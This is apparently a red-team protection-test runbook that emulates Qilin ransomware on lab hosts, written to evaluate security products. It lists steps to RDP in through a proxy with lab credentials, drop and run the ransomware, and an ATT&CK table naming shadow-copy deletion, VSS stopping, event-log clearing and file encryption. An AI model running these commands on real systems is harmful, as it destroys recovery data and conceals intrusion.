# Protections Test 3 Scenario

[1]:https://www.ahnlab.com/en/contents/content-center/35984

[2]:https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/

[3]:https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion

[4]:https://www.picussecurity.com/resource/blog/qilin-ransomware

## Setup

### Procedures

- ☣️ Initiate an RDP session to the Kali attack host `trex (75.2.0.70)` if one
does not already exist.

  | Destination | Username | Password
  |  - | - | -
  | 75.2.0.70 | op1 | Atrocious-Cathedral

## Step 1 - Initial Access and Command and Control

### Voice Track

The adversary RDPs into the victim workstation from attacker-controlled
infrastructure (through a proxy) using previously obtained credentials
(white-carded). Once on the victim workstation, the adversary transfers the
Qilin ransomware over the RDP connection and opens up a command prompt to
prepare to execute the ransomware. (Note: initial access skips SSO and Guacamole
to keep this test Windows-only)

### Procedures

- ☣️ In Kali, open a new bash terminal and run the following commands to stage the
payload in a separate local directory and connect to the victim workstation over
xfreerdp through proxychains.

  ```bash
  mkdir /tmp/test3;
  cp /opt/kalidev/clickfix_qilin/Resources/payloads/baryonyxevolved.exe /tmp/test3;
  proxychains4 -f /etc/proxy-prot-test-3.conf xfreerdp +clipboard /u:islasorna\\nvanowen /p:"Debugger-Ember" /v:10.23.4.103 /drive:X,/tmp/test3
  ```

- ☣️ In the xfreerdp session to the workstation, open an administrator *command
prompt* (NOT powershell) by typing `command prompt` in the Windows search bar
and right-clicking > Run as administrator.

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Stage | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | - | -
| Initial Access | T1078.002 | Valid Accounts: Domain Accounts | Windows | `nvanowen` logs into `dilopho (10.23.4.103)` | Critical | Early | Adversary logs into victim workstation as `nvanowen` | dilopho (10.23.4.103) | nvanowen | - | -
| Initial Access | T1021.001 | Remote Services: Remote Desktop Protocol | Windows | `nvanowen` logs into `dilopho (10.23.4.103)` over RDP | Critical | Early | Adversary RDPs into victim workstation as `nvanowen` | dilopho (10.23.4.103) | nvanowen | - | -
| Command and Control | T1105 | Ingress Tool Transfer | Windows | `baryonyxevolved.exe` is written to `\\tsclient\X\baryonyxevolved.exe` | Critical | Early | Adversary ingresses `baryonyxevolved.exe` to  `\\tsclient\X\` | dilopho (10.23.4.103) | nvanowen | - | -
| Execution | T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Windows | Adversary opens a command prompt. | Medium | Mid | Adversary opens a command prompt. | dilopho (10.23.4.103) | nvanowen | - | -

## Step 2 - Impact

### Voice Track

After the adversary successfully ingresses the ransomware to the target
workstation over the xfreerdp session, the adversary copies the ransomware to
the main filesystem and executes it. Upon execution, the ransomware will delete
all volume shadow copies, continuously clear Windows event logs, stop services
and processes that could interfere with encryption, and traverse through the
file system to encrypt files using AES-256-CTR. The ransomware will also drop a
ransom note in affected directories and will change the wallpaper to a
ransomware image.

### Procedures

- ☣️ In the elevated command prompt, run the following command to move the
Qilin ransomware to the user's home directory and execute it from there. Wait
several minutes for the ransomware to output the ASCII art and finish execution,
or for the vendor to block. (Note: we move the ransomware prior to execution,
because executing it directly from the tsclient drive is too slow)

  ```cmd
  move "\\tsclient\X\baryonyxevolved.exe" C:\Users\nvanowen\baryonyxevolved.exe && C:\Users\nvanowen\baryonyxevolved.exe --pw "PLEASEEEEE!!!!!!"
  ```

  - ***Expected Output***

    ```text
     _     _  __        __ _           _
    | |   (_)/ _|      / _(_)         | |
    | |    _| |_ ___  | |_ _ _ __   __| |___    __ _  __      ____ _ _   _
    | |   | |  _/ _ \ |  _| | '_ \ / _` / __|  / _` | \ \ /\ / / _` | | | |
    | |___| | ||  __/ | | | | | | | (_| \__ \ | (_| |  \ V  V / (_| | |_| |
    \_____/_|_| \___| |_| |_|_| |_|\__,_|___/  \__,_|   \_/\_/ \__,_|\__, |
                                                                      __/ |
                                                                     |___/
    ```

- 🕑 Record the timestamp

- On the victim workstation, open file explorer and verify that files have been
encrypted and renamed and that the ransom note was dropped affected directories
(e.g. in `C:\Users\Public`). Note that the wallpaper change will not be visible
during your current RDP/Guacamole session.

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Stage | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | - | -
| Defense Evasion | T1480.002 | Execution Guardrails: Mutual Exclusion | Windows | Qilin ransomware `C:\Users\nvanowen\baryonyxevolved.exe` creates global mutex `Global\21eebd18-cffd-4fd5-ac27-962322291d31` to ensure only one instance runs at a time on the host. | Medium | Mid | Ransomware creates a mutex to ensure only one instance runs at a time on the host. | dilopho (10.23.4.103) | nvanowen | [mutex_check](../Resources/qilin/src/evasion.rs#L13-L57) | [1], [3]
| Execution | T1059.001 | Command and Scripting Interpreter: PowerShell | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` executes PowerShell. | Medium | Mid | Ransomware executes PowerShell commands. | dilopho (10.23.4.103) | nvanowen | [clear_logs](../Resources/qilin/src/evasion.rs#L59-L81) | [1], [2], [3], [4]
| Defense Evasion | T1070.001 | Indicator Removal: Clear Windows Event Logs | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` runs the `Get-WinEvent` and `[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog` PowerShell commands to delete Windows Event logs periodically. | High | Mid | Ransomware runs the `Get-WinEvent` and `[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog` PowerShell commands to delete Windows Event logs periodically. | dilopho (10.23.4.103) | nvanowen | [clear_logs](../Resources/qilin/src/evasion.rs#L59-L81) | [1], [2], [3], [4]
| Impact | T1490 | Inhibit System Recovery | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` executes `vssadmin.exe Delete Shadows /all /quiet`. | Critical | Late | `baryonyxevolved.exe` runs `vssadmin.exe Delete Shadows /all /quiet` to delete shadow copies | dilopho (10.23.4.103) | nvanowen | [disable_vss](../Resources/qilin/src/impact.rs#L183-L189) | [1], [2], [3], [4]
| Impact | T1489 | Service Stop | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` executes `net.exe stop vss`. | High | Late | `baryonyxevolved.exe` stops the VSS service by running `net.exe stop vss` | dilopho (10.23.4.103) | nvanowen | [disable_vss](../Resources/qilin/src/impact.rs#L191-L197) | [1], [2], [3], [4]
| Impact | T1489 | Service Stop | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` stops various services in preparation for encryption. | High | Late | `baryonyxevolved.exe` stops various services in preparation for encryption | dilopho (10.23.4.103) | nvanowen | [terminate_services](../Resources/qilin/src/impact.rs#L208-L249) | [1], [2], [3], [4]
| Impact | T1489 | Service Stop | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` stops various processes in preparation for encryption. | High | Late | `baryonyxevolved.exe` stops various processes in preparation for encryption | dilopho (10.23.4.103) | nvanowen | [terminate_services](../Resources/qilin/src/impact.rs#L208-L249) | [1], [2], [3], [4]
| Defense Evasion | T1222 | File and Directory Permissions Modification | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` executes `fsutil behavior set SymlinkEvaluation R2R:1` and `fsutil behavior set SymlinkEvaluation R2L:1` | Medium | Late | Ransomware executes `fsutil behavior set SymlinkEvaluation R2R:1` and `fsutil behavior set SymlinkEvaluation R2L:1` to set symbolic link behavior. | dilopho (10.23.4.103) | nvanowen | [fsutil](../Resources/qilin/src/main.rs#L193-L205) | [2], [4]
| Discovery | T1083 | File and Directory Discovery | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` iterates over the file system to look for files to encrypt | Low | Late | Ransomware iterates over the file system to look for files to encrypt | dilopho (10.23.4.103) | nvanowen | [enumerate_and_encrypt](../Resources/qilin/src/impact.rs#L457-L476) | [1], [2], [3], [4]
| Discovery | T1135 | Network Share Discovery | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` discovers and iterates over mounted network shares to look for files to encrypt | Low | Late | Ransomware iterates over mounted network shares to look for files to encrypt | dilopho (10.23.4.103) | nvanowen | [discover disks and drives](../Resources/qilin/src/main.rs#L216-L236) | [2], [3], [4]
| Impact | T1486 | Data Encrypted for Impact | Windows | `C:\Users\nvanowen\baryonyxevolved.exe` encrypts files using AES-256-CTR and adds a custom extension | Critical | Late | `baryonyxevolved.exe` encrypts files using AES-256-CTR and adds a custom extension | dilopho (10.23.4.103) | nvanowen | [encrypt](../Resources/qilin/src/encrypt.rs#L87-L116) | [1], [3], [4]

## End of Test

### Voice Track

This step includes the shutdown procedures for the end of this Protections Test

### Procedures

- In your xfreerdp session to `dilopho (10.23.4.103)`, close all windows and sign
out.

- In a Kali bash terminal, run the following command to delete the temp payloads
directory

  ```bash
  rm -rf /tmp/test3
  ```
